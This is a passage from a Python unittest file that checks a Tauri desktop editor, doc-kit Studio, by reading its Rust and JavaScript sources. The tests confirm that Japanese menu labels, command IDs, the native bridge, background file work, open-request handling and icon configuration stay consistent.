                self.assertRegex(label, japanese)
            else:
                self.assertEqual(
                    label, js_labels.get(cid), f"native menu item {cid!r} reads differently from Studio's own menu and palette"
                )
        submenus = re.findall(r'SubmenuBuilder::new\(app,\s*"([^"]+)"\)', menu_src)
        self.assertEqual(len(submenus), 6)
        self.assertEqual([t for t in submenus if t != "doc-kit Studio" and not japanese.search(t)], [], "submenus get Japanese titles")
        self.assertNotRegex(menu_src, r"PredefinedMenuItem::\w+\(\s*app\s*,\s*None", "OS-provided items need a Japanese title")
        for text in re.findall(r'PredefinedMenuItem::\w+\(\s*app\s*,\s*Some\("([^"]+)"\)', menu_src):
            self.assertRegex(text, japanese)

    def test_native_menu_ids_and_dk_native_bridge_match_studio_js(self):
        menu_src = (REPO / "desktop" / "src-tauri" / "src" / "menu.rs").read_text(encoding="utf-8")
        lib_src = (REPO / "desktop" / "src-tauri" / "src" / "lib.rs").read_text(encoding="utf-8")
        app_js = (REPO / "doc_kit" / "studio" / "js" / "app.js").read_text(encoding="utf-8")
        commands_js = (REPO / "doc_kit" / "studio" / "js" / "commands.js").read_text(encoding="utf-8")

        menu_ids = set(re.findall(r'menu_item\s*\(\s*app\s*,\s*"([^"]+)"', menu_src))
        self.assertIn("app-quit", menu_ids)
        self.assertIsNotNone(re.search(r'id\s*==\s*"app-quit"', lib_src), "lib.rs must handle app-quit natively")
        expected_js_menu_ids = menu_ids - {"app-quit"}
        self.assertTrue(expected_js_menu_ids, "expected at least one JS-handled menu ID")

        table_start = commands_js.index("const COMMANDS = [")
        table = commands_js[table_start : commands_js.index("\n];", table_start)]
        rows = re.findall(r"^\s*\{\s*id:\s*'([^']+)'(.*)$", table, flags=re.M)
        all_ids = [cid for cid, _ in rows]
        self.assertEqual(len(all_ids), len(set(all_ids)), f"duplicate command ids: {sorted(all_ids)}")
        js_menu_ids = {cid for cid, rest in rows if re.search(r"\bmenu:\s*true\b", rest)}
        self.assertEqual(
            js_menu_ids,
            expected_js_menu_ids,
            f"menu IDs but app-quit must be the COMMANDS marked menu: true; JS-only={sorted(js_menu_ids - expected_js_menu_ids)}, Rust-only={sorted(expected_js_menu_ids - js_menu_ids)}",
        )

        nm = re.search(r"window\.__dkNative\s*=\s*\{", app_js)
        self.assertIsNotNone(nm, "missing window.__dkNative definition in doc_kit/studio/js/app.js")
        bridge_body = self._extract_balanced(app_js, nm.end() - 1, "{", "}")

        am = re.search(r"\baction\s*\(([^)]*)\)\s*\{", bridge_body)
        self.assertIsNotNone(am, "missing action(id) handler in window.__dkNative")
        action_body = self._extract_balanced(bridge_body, am.end() - 1, "{", "}")
        self.assertRegex(
            action_body, r"\brunCommand\(\s*" + re.escape(am.group(1).strip()) + r"\s*\)", "action(id) must dispatch through runCommand"
        )

        accels = dict(re.findall(r'menu_item\(\s*app\s*,\s*"([^"]+)"\s*,\s*"[^"]*"\s*,\s*(None|Some\("[^"]*"\))', menu_src))

        def to_spec(acc: str) -> str:
            if acc == "None":
                return ""
            parts = re.fullmatch(r'Some\("(.*)"\)', acc).group(1).replace("\\\\", "\\").split("+")
            names = {"CmdOrCtrl": "mod", "Shift": "shift", "Alt": "alt"}
            return "+".join([names[m] for m in parts[:-1]] + [parts[-1].lower()])

        self.assertEqual(set(accels), menu_ids, "could not read every menu item's accelerator from menu.rs")
        for cid, rest in rows:
            if cid not in js_menu_ids:
                continue
            km = re.search(r"keys:\s*\[\s*'((?:[^'\\]|\\.)*)'", rest)
            first = km.group(1).replace("\\\\", "\\") if km else ""
            self.assertEqual(
                first,
                to_spec(accels[cid]),
                f"{cid}: first key {first!r} != native accelerator {accels[cid]} (the menu owns that key; JS runs any other listed key)",
            )

        rust_bridge_calls = set(re.findall(r"window\.__dkNative\.([A-Za-z_$][\w$]*)\s*\(", lib_src))
        self.assertTrue(rust_bridge_calls, "expected at least one Rust->JS __dkNative call")
        js_bridge_methods = self._parse_js_object_top_level_members(bridge_body)
        self.assertEqual(
            rust_bridge_calls,
            js_bridge_methods,
            f"__dkNative bridge mismatch: Rust calls {sorted(rust_bridge_calls)}, JS defines {sorted(js_bridge_methods)}",
        )

    def test_non_unicode_launch_arguments_and_os_open_requests_reach_studio_once_and_report_extra_paths_issue_104(self):
        lib_src = (REPO / "desktop" / "src-tauri" / "src" / "lib.rs").read_text(encoding="utf-8")
        cmd_src = (REPO / "desktop" / "src-tauri" / "src" / "commands.rs").read_text(encoding="utf-8")
        app_js = (REPO / "doc_kit" / "studio" / "js" / "app.js").read_text(encoding="utf-8")
        desktop_src = lib_src + cmd_src
        self.assertNotRegex(desktop_src, r"\benv::args\(\)", "std::env::args() panics on a non-UTF-8 argument; use args_os()")
        self.assertIn("launch_request_from_args(std::env::args_os())", cmd_src)
        self.assertIn(".take_on_ready()", cmd_src, "an open request is held until the frontend asks")
        self.assertNotIn("PendingOpen", desktop_src, "the pending slot is replaced by dockit_core::OpenQueue")
        self.assertIn(".offer(", lib_src)
        self.assertNotRegex(lib_src, r"paths\.first\(\)|\bbreak;", "extra dropped/opened paths must be counted, not skipped")
        self.assertIn("OpenRequest::from_paths(", lib_src)
        self.assertRegex(lib_src, r"__dkNative\.open(?:Folder|File)\(\{json\}, \{opts\}\)", "Rust passes the count of unopened paths along")
        nm = re.search(r"window\.__dkNative\s*=\s*\{", app_js)
        bridge_body = self._extract_balanced(app_js, nm.end() - 1, "{", "}")
        self.assertRegex(bridge_body, r"openFolder\(payload, opts = \{\}\)")
        self.assertIn("noteIgnoredPaths(opts.ignored)", bridge_body)
        self.assertRegex(app_js, r"function noteIgnoredPaths\(n\)\s*\{[^}]*showToast\(")
        boot = app_js[app_js.index("get_initial_target") :]
        self.assertIn("noteIgnoredPaths(init.ignored)", boot[:600], "an initial target's extra paths are reported too")

    def test_file_work_runs_off_the_main_thread_and_studio_shows_limits_issue_98(self):
        lib_src = (REPO / "desktop" / "src-tauri" / "src" / "lib.rs").read_text(encoding="utf-8")
        cmd_src = (REPO / "desktop" / "src-tauri" / "src" / "commands.rs").read_text(encoding="utf-8")
        workspace_js = (REPO / "doc_kit" / "studio" / "js" / "workspace.js").read_text(encoding="utf-8")
        app_js = (REPO / "doc_kit" / "studio" / "js" / "app.js").read_text(encoding="utf-8")
        commands = re.findall(r"#\[tauri::command\]\s*pub\s+(async\s+)?fn\s+([a-z_][a-z0-9_]*)", cmd_src)
        self.assertTrue(commands)
        commands_that_only_store_a_bool = {"set_dirty_state"}
        for is_async, name in commands:
            if name not in commands_that_only_store_a_bool:
                self.assertTrue(is_async, f"{name} must be an async command (plain fn commands run on the main thread)")
        for blocking_call in (
            "read_verified(",
            "write_verified(",
            "open_target(",
            "list_markdown(",
            "search_files(",
            "build_folder_payload(",
        ):
            for m in re.finditer(re.escape(blocking_call), cmd_src):
                line = cmd_src[cmd_src.rfind("\n", 0, m.start()) + 1 : cmd_src.find("\n", m.start())]
                window = cmd_src[max(0, m.start() - 400) : m.start()]
                self.assertTrue(
                    "blocking(" in window or "spawn_blocking" in window or line.lstrip().startswith("pub fn open_request_target"),
                    f"{blocking_call} outside a blocking task in commands.rs: {line.strip()!r}",
                )
        self.assertRegex(
            lib_src,
            r"fn dispatch_request\([^)]*\) \{\s*tauri::async_runtime::spawn_blocking\(move \|\|",
            "OS opens (drop, Finder) are dispatched from a blocking task, not the event loop",
        )
        self.assertNotIn("build_folder_payload(", lib_src)
        self.assertNotIn("read_verified(", lib_src)
        self.assertIn("window.__dkNative.notice(", lib_src, "a failed OS open reaches the user")
        self.assertIn('format!("{}: {e}", request.path.display())', cmd_src, "a drive root or / has no file name: name the whole path")
        self.assertRegex(app_js, r"notice\(message\)\s*\{\s*showToast\(")
        self.assertRegex(
            app_js, r"catch \(e\) \{ showToast\('開けませんでした: ' \+ errorText\(e\)\); \}", "Studio's own failed calls show a toast"
        )
        self.assertIn("const seq = ++projSeq;", workspace_js)
        self.assertIn("if (seq !== projSeq", workspace_js, "an answer to an older project search never overwrites a newer one")
        self.assertIn("res.truncated", workspace_js, "a capped project search listing says so")

    def test_project_search_outside_the_grant_is_an_error_toast_not_an_empty_no_matches_result_issue_87(self):
        cmd_src = (REPO / "desktop" / "src-tauri" / "src" / "commands.rs").read_text(encoding="utf-8")
        workspace_js = (REPO / "doc_kit" / "studio" / "js" / "workspace.js").read_text(encoding="utf-8")
        m = re.search(r"pub async fn search_in_folder\([^)]*\) -> Result<Vec<SearchHit>, String> \{", cmd_src)
        self.assertIsNotNone(m)
        body = self._extract_balanced(cmd_src, m.end() - 1, "{", "}")
        grant = body.index(".authorize_dir(&p)")
        self.assertNotIn("return Ok(Vec::new())", body[: body.index("query.trim().is_empty()")])
        self.assertRegex(body[grant:], r"^\.authorize_dir\(&p\)\)\s*\.ok_or_else\(\|\| ScopeError::AccessDenied\.to_string\(\)\)\?;")
        self.assertRegex(workspace_js, r"catch \(e\) \{\s*hits = \[\];\s*if \(seq === projSeq\) showToast\(")

    def test_os_opens_ask_about_unsaved_edits_in_rust_once_before_replacing_the_workspace_grant_issue_96(self):
        lib_src = (REPO / "desktop" / "src-tauri" / "src" / "lib.rs").read_text(encoding="utf-8")
        cmd_src = (REPO / "desktop" / "src-tauri" / "src" / "commands.rs").read_text(encoding="utf-8")
        m = re.search(r"fn open_after_confirm\([^)]*\) \{", lib_src)
        self.assertIsNotNone(m, "lib.rs must route OS opens through open_after_confirm")
        body = self._extract_balanced(lib_src, m.end() - 1, "{", "}")
        self.assertIn(".is_dirty()", body)
        self.assertIn("discard_prompt(", body)
        self.assertLess(body.index(".is_dirty()"), body.index("dispatch_request("))
        self.assertEqual(lib_src.count("dispatch_request("), 1 + body.count("dispatch_request("), "only open_after_confirm dispatches")
        self.assertIn('\\"skipConfirm\\":{}', lib_src, "Studio does not ask a second time")
        self.assertIn("fn discard_prompt(", cmd_src)
        self.assertIn("discard_prompt(kind.as_deref())", cmd_src)
        self.assertIn("ScopeError::RefusedRoot", cmd_src, "a refused drive, volume or home folder is reported as such")
        self.assertIn("is_refused_root(", cmd_src)
        workspace_js = (REPO / "doc_kit" / "studio" / "js" / "workspace.js").read_text(encoding="utf-8")
        fm = re.search(r"async function applyOpenedFolder\([^)]*\) \{", workspace_js)
        folder_body = self._extract_balanced(workspace_js, fm.end() - 1, "{", "}")
        self.assertRegex(folder_body, r"if \(pick && \(await openByPath\(")
        self.assertRegex(
            folder_body,
            r"setDocument\(\{ name: 'untitled\.md', text: PRESETS\.blank \}\)",
            "a new folder that opens no document starts a blank one, not the replaced workspace's unsaveable path",
        )

    def test_desktop_crate_builds_no_mobile_scaffolding_no_library_and_only_the_icons_it_uses_issue_103(self):
        src_tauri = REPO / "desktop" / "src-tauri"
        cargo = (src_tauri / "Cargo.toml").read_text(encoding="utf-8")
        self.assertRegex(cargo, r'(?m)^crate-type\s*=\s*\["rlib"\]\s*$')
        rust_src = "".join(p.read_text(encoding="utf-8") for p in sorted((src_tauri / "src").glob("*.rs")))
        for leftover in ("mobile_entry_point", 'target_os = "ios"', "cfg(mobile)"):
            self.assertNotIn(leftover, rust_src)
        conf = json.loads((src_tauri / "tauri.conf.json").read_text(encoding="utf-8"))
        listed = conf["bundle"]["icon"]
        on_disk = sorted("icons/" + p.name for p in (src_tauri / "icons").iterdir())
        self.assertEqual(sorted(listed), on_disk, "an icon file nobody references, or a referenced one that is missing")
        pngs = [p for p in listed if p.endswith(".png")]

        def png_width(rel: str) -> int:
            return int.from_bytes((src_tauri / rel).read_bytes()[16:20], "big")

        self.assertEqual(png_width(pngs[0]), max(png_width(p) for p in pngs), "Linux takes the window icon from the first PNG listed")


if __name__ == "__main__":
    unittest.main(verbosity=2)
